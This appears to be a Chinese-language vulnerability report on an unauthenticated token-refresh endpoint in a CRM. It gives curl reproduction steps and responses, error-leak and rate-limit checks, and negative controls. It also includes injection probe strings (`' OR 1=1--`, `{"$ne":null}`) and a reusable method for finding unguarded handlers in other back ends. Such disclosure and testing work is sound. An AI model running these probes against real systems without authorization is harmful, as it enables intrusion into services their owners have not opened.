# KStore CRM `/v1/users/b2b/refresh` 漏挂鉴权守卫：零凭据打进 refresh 业务层

## 0. 一句话结论

`POST /v1/users/b2b/refresh` 在 `/v1/users/b2b/*` 独立挂载子树内，**未挂鉴权守卫**。
零凭据提交 `{"refresh_token":"任意非空值"}` 即执行进 refresh handler 并抛出未捕获异常（500）；
同源 stage 主机把内部方法名与上游错误码原文回显出来。
空值被参数校验层挡成 400 —— **400 与 500 的同一响应族分叉，就是"未挂守卫"的判据**（而不是"看到 401 才算有守卫"）。

边界：本次**未取得任何 accessToken / refreshToken / Cookie / 会话，也未读出业务数据**。
所以本条价值是「路由级鉴权缺口 + 内部错误信息泄露 + 无速率限制」，不是账号接管、也不是获卡通道。

## 1. 前置条件

- 零账号 / 零 Cookie / 零 Authorization / 零 Bearer。
- 不需要 `storeId` 头：带与不带响应逐字节相同（它不是鉴权凭据）。
- 只要网络能到该主机即可，Cloudflare 前置路径也可（不必 `--resolve` 直连源站）。
- `curl --noproxy '*'`（本机 mitm 代理会改写响应体，造成假阴性）。
- 目标主机形如 `prod-platform-<brand>-crm.<domain>`，stage 同源主机形如 `stage-platform-<brand>-crm.<domain>`。

## 2. 复现步骤（按顺序，六步缺一不可）

```bash
H=https://prod-platform-<brand>-crm.<domain>
S=https://stage-platform-<brand>-crm.<domain>
C=(-H 'Content-Type: application/json' --noproxy '*')
```

### 2.1 空值 → 400（参数校验层可达，路由真实注册）

```bash
curl -sS "${C[@]}" -X POST "$H/v1/users/b2b/refresh" \
  --data-binary '{"refresh_token":""}' -w '\n[%{http_code} %{size_download}B]\n'
# HTTP/2 400, content-length: 102
# {"error":"Invalid request","errCode":"BAD_REQUEST","requestId":"ed6bb986-..."}
```

### 2.2 非空值 → 500（穿过校验层进入业务逻辑，无人拦）

```bash
curl -sS "${C[@]}" -X POST "$H/v1/users/b2b/refresh" \
  --data-binary '{"refresh_token":"zz9f2a"}' -w '\n[%{http_code} %{size_download}B]\n'
# HTTP/2 500, content-length: 123
# {"error":"An internal error occurred","errCode":"INTERNAL_SERVER_ERROR","requestId":"f0b3ea84-..."}
```

**判据**：同一个端点、同一个响应信封，空值 400 / 非空值 500。
若是鉴权守卫在位，匿名请求会在进入 handler 前统一 401 `Authentication required`。

### 2.3 stage 同源主机回显内部错误原文（错误信息泄露）

```bash
curl -sS "${C[@]}" -X POST "$S/v1/users/b2b/refresh" --data-binary '{"refresh_token":"zz9f2a"}'
# HTTP/2 500, content-length: 158
# {"error":"failed to refresh token: Code: 530, Message: error code: 1016","errCode":"INTERNAL_SERVER_ERROR",...}
```

stage 侧明文出现方法语义 `failed to refresh token` 与上游错误 `Code: 530 / error code: 1016`，
坐实是本机 refresh handler 真实执行，而不是空壳路由；同时也证明存在内部错误信息泄露（prod 侧被兜底文案掩盖）。

### 2.4 字段契约唯一为 snake_case

```bash
{"refresh_token":"abc"}  → 500  ← 唯一进入业务层的字段名
{"refreshToken":"abc"}   → 400  ← camelCase 被拒（与同子树 login 的 camelCase 契约相反 ⇒ 不同 handler）
{"token"/"access_token"/"refresh"/"jwt"/"refresh_token_id"} → 全部 400
```

解析器只接受 `application/json`；`application/x-www-form-urlencoded` / `text/plain` 均 400。

### 2.5 无速率限制

40 连发（单连接串行，约 4.3 req/s，总 9.38s）：`500 × 40`，无 429、无 `Retry-After`。

### 2.6 阴性对照（证明是该端点自身漏挂，不是整站放开）

```bash
GET  /v1/approvals/requests       → 401 / 111B {"errCode":"UNAUTHORIZED"}
GET  /v1/jobs                     → 401 / 111B
POST /v1/jobs/enqueue             → 401 / 111B
PUT  /v1/cohorts                  → 401 / 111B
GET  /v1/user-roles               → 401 / 111B
PUT  /v1/stores/<slug>/products   → 401 / 111B
POST /v1/users/b2b/login          → 401 / 111B（同子树内 login 有守卫）
```

## 3. 判据陷阱（本族最容易误判的三点）

| 陷阱 | 事实 |
|---|---|
| 用 19B 404 判"路由未注册" | **19B 原生 404 只存在于 `/v1` 之外**：`GET /zz-rand-8f3a2c` → 404/19B；而 `GET /v1/zz-rand-8f3a2c` → 401/111B。`/v1` 下不能用 19B 判未注册。 |
| 扫出 405 就当缺口 | `/v1/users/b2b/{任意单段}` 是 `{id}` 参数路由 catch-all（`allow: DELETE`），"扫出 405"是判据陷阱。**只有 `allow` 含 POST 才算静态 POST 路由**；全子树静态 POST 只有 `login` 与 `refresh`。 |
| 405 等于未挂鉴权 | `PUT /v1/stores` 返回 `405 allow: PUT`，真发 PUT 仍 401/111B。405 只是方法不匹配。 |

## 4. 已证否 / 影响边界（诚实记录，别超卖）

- **不是 token oracle**：`refresh_token` 取 UUID v4 / HS256 JWT / 16 位随机 / base64 / 真实 creatorUserId / 2000 字节长串 / `' OR 1=1--` / `{"$ne":null}` / 控制字符，每种各 2 次全部 `500 / 123B`，文案与字节数逐字相同 → 无法区分 token 真假或是否存在于库。
- 未取得任何 accessToken / refreshToken / Cookie / 会话；未读出任何业务数据；未触达订单、兑换凭证、发卡面。
- 已证实：匿名可反复触发该 handler 的后端存储层调用；内部错误文案/上游错误码泄露；无速率限制。
- **证伪条件**：该端点开始返回 401 `Authentication required` ⇒ 守卫已补，本条不成立。

## 5. 失败时的常见原因

| 回显 | 原因 / 处置 |
|---|---|
| 401 / 111B `UNAUTHORIZED` | 守卫已补上（或该环境构建不同），本条证伪 |
| 404 / 19B | 打到了 `/v1` 之外的路径，检查前缀 |
| 任意值都 400 | 字段名不是 `refresh_token`，或 Content-Type 不是 `application/json` |
| 500 体里没有内部方法名 | 用 prod 主机（有兜底文案），换 stage 同源主机看原文 |
| 全部请求异常/回显漂移 | 走了本机代理，补 `--noproxy '*'` 或 `requests trust_env=False` |

## 6. 一句话复用

遇到任何自研 CRM/后台的 `/v1/<group>/*` 独立挂载子树，先用「空值 vs 非空值」两发看是否存在 400→500 分叉；
分叉成立即说明该 handler 未挂守卫，再拿同主机其它端点的 401 做阴性对照确认是"端点自身漏挂"。